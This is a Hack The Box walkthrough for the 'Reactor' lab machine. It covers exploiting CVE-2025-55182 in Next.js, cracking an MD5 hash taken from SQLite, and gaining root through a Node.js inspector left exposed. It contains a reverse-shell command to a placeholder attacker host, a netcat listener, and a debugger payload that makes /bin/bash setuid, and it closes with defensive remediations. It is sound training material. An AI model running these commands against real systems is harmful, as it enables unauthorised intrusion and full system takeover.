---
title: "Reactor — Hack The Box Linux Walkthrough"
description: "Complete walkthrough of HTB Reactor: identifying Next.js React Server Components on port 3000, exploiting React2Shell (CVE-2025-55182) for initial access, extracting credentials from SQLite, and escalating to root via an exposed local Node.js V8 inspector (--inspect)."
pubDate: 2026-07-24
platform: "Hack The Box"
os: "Linux"
difficulty: "Easy"
category: "Web & Local PrivEsc"
order: 5
tags: ["htb", "linux", "nextjs", "react2shell", "cve-2025-55182", "nodejs-inspector"]
---

## 1. Introduction

**Reactor** is a modern Linux/web machine showcasing two realistic vulnerabilities: an unauthenticated **React Server Components (RSC)** deserialization flaw (**CVE-2025-55182 / React2Shell**) on a Next.js monitoring dashboard, followed by a classic post-exploitation error—a **root-privileged Node.js process running with `--inspect` bound to `127.0.0.1:9229`**.

The takeaway mirrors [DevHub](/labs/devhub/): binding a debug or inspector socket to `localhost` only blocks external scanners. Once an attacker achieves any local shell, `127.0.0.1` is completely exposed.

---

## 2. Complete Attack Chain

```text
External Attacker
          |
          v
  Next.js Dashboard (:3000)
   CVE-2025-55182 (React2Shell RSC Flight RCE)
          |
          v
  Initial Shell (node user)
   Enumerate /opt/reactor-app/reactor.db (SQLite)
          |
          v
  Crack Engineer MD5 Hash (Hashcat -m 0)
   SSH as engineer -> user.txt
          |
          v
  Local Enumeration (ss -lntp / ps aux)
   Node.js --inspect=127.0.0.1:9229 (root)
          |
          v
  SSH Tunnel (-L 9229) + Chrome DevTools Protocol (CDP)
   child_process.execSync -> root.txt
```

---

## 3. Reconnaissance

Start with a full TCP service and version scan:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/reactor
```

Open ports:

```text
22/tcp    open  ssh   OpenSSH 9.6p1 Ubuntu
3000/tcp  open  http  Next.js (Vary: RSC, Next-Router-State-Tree, X-Powered-By: Next.js)
```

Notice the **`Vary: RSC, Next-Router-State-Tree`** and **`X-Powered-By: Next.js`** headers right inside the Nmap fingerprint output. Those headers immediately confirm the application uses **React Server Components (RSC)** and the App Router **Flight protocol** to serialize server-to-client and action payloads.

Add the hostname to `/etc/hosts`:

```bash
echo "<TARGET_IP> reactor.htb" | sudo tee -a /etc/hosts
```

---

## 4. Initial Access: React2Shell (`CVE-2025-55182`)

### Internal Mechanism

React Server Components execute component logic and Server Actions directly inside the Node.js runtime and communicate over the **Flight protocol** (a line-delimited serialization format sent in HTTP `POST` bodies and response streams). In vulnerable versions of React/Next.js (**CVE-2025-55182**), improper handling of deserialized Flight protocol references and chunk resolution allows an unauthenticated attacker to achieve arbitrary JavaScript execution inside the server-side Node.js process.

Browsing `http://reactor.htb:3000` loads the *ReactorWatch* monitoring interface. Start a reverse-shell listener on your attacking machine:

```bash
nc -lvnp 4444
```

Run a verified proof-of-concept for `CVE-2025-55182` against `http://reactor.htb:3000` to trigger a reverse shell as the `node` service account:

```bash
python3 react2shell.py -u http://reactor.htb:3000 --cmd "bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'"
```

Upgrade the caught shell to an interactive PTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

---

## 5. Lateral Movement to `engineer` (SQLite Credential Recovery)

Inspect the web application directory (typically `/opt/reactor-app` or the current working directory):

```bash
ls -la /opt/reactor-app
```

Inside sits an embedded SQLite database (`reactor.db`). Because SQLite stores the entire database in a single file with no authentication layer of its own, any user with filesystem read access can inspect every table:

```bash
sqlite3 /opt/reactor-app/reactor.db ".tables"
sqlite3 /opt/reactor-app/reactor.db "SELECT * FROM users;"
```

An unsalted **MD5** password hash is stored for the **`engineer`** user. Because MD5 lacks both a per-user salt and computational cost (unlike Argon2id or bcrypt), modern GPUs test billions of candidates per second. Crack it offline with Hashcat mode **`0`**:

```bash
hashcat -m 0 engineer.hash /usr/share/wordlists/rockyou.txt -O
```

Use the recovered password to log in via SSH and collect `user.txt`:

```bash
ssh engineer@reactor.htb
cat ~/user.txt
```

---

## 6. Privilege Escalation to `root` (Node.js `--inspect`)

Check listening localhost sockets and running process command-line flags:

```bash
ss -lntp
ps aux | grep -i node
```

One `node` process is running as **`root`** with **`--inspect=127.0.0.1:9229`** enabled.

### Why `--inspect` Means Instant Code Execution

When Node.js starts with `--inspect`, the V8 engine opens a **Chrome DevTools Protocol (CDP)** HTTP + WebSocket debugging server with **no authentication**. Anyone who can reach that TCP port can query `/json/list` to obtain the target `webSocketDebuggerUrl`, connect over WebSocket, and call `Runtime.evaluate` to execute arbitrary JavaScript—including `require('child_process').execSync(...)`—directly inside the privileged Node.js process.

Forward port `9229` to your attacking machine over SSH:

```bash
ssh -L 9229:127.0.0.1:9229 engineer@reactor.htb
```

- `-L 9229:127.0.0.1:9229`: bind port `9229` on your local machine and tunnel connections through SSH to `127.0.0.1:9229` on the target host.

Verify the debugger metadata endpoint from your machine:

```bash
curl -s http://127.0.0.1:9229/json/list
```

Connect using Chrome (`chrome://inspect` → Open dedicated DevTools for Node) or a lightweight CDP WebSocket client, and evaluate JavaScript inside the **root** V8 context:

```javascript
const { execSync } = require('child_process');
execSync('chmod +s /bin/bash');
```

Back on your `engineer` SSH session, spawn a root shell (`-p` preserves `euid=0`) and capture `root.txt`:

```bash
/bin/bash -p
id && cat /root/root.txt
```

---

## 7. Detection & Defensive Remediation

| Vulnerability | Defensive Control |
|---|---|
| React2Shell RSC deserialization (`CVE-2025-55182`) | Upgrade React and Next.js to patched versions immediately; run web runtimes as unprivileged service users with restricted filesystem access |
| Unsalted MD5 hashes in SQLite | Replace MD5 with **Argon2id** or **bcrypt** with per-user salts and enforce strict file permissions (`0600`) on `reactor.db` |
| Root Node.js `--inspect` listener | Never deploy production services with `--inspect` or `--inspect-brk`; run background Node.js services under dedicated non-root users; audit listening loopback sockets with `ss -lntp` |

---

## 8. References

- **Node.js Documentation** — *Debugging Node.js & Inspector Security Implications*
- **Chrome DevTools Protocol Specification** — `Runtime.evaluate`
- **OWASP Password Storage Cheat Sheet** — Argon2id / bcrypt vs legacy MD5
- **MITRE ATT&CK T1190** — *Exploit Public-Facing Application*
- **MITRE ATT&CK T1572** — *Protocol Tunneling*
- **MITRE ATT&CK T1548.001** — *Abuse Elevation Control Mechanism: Setuid and Setgid*
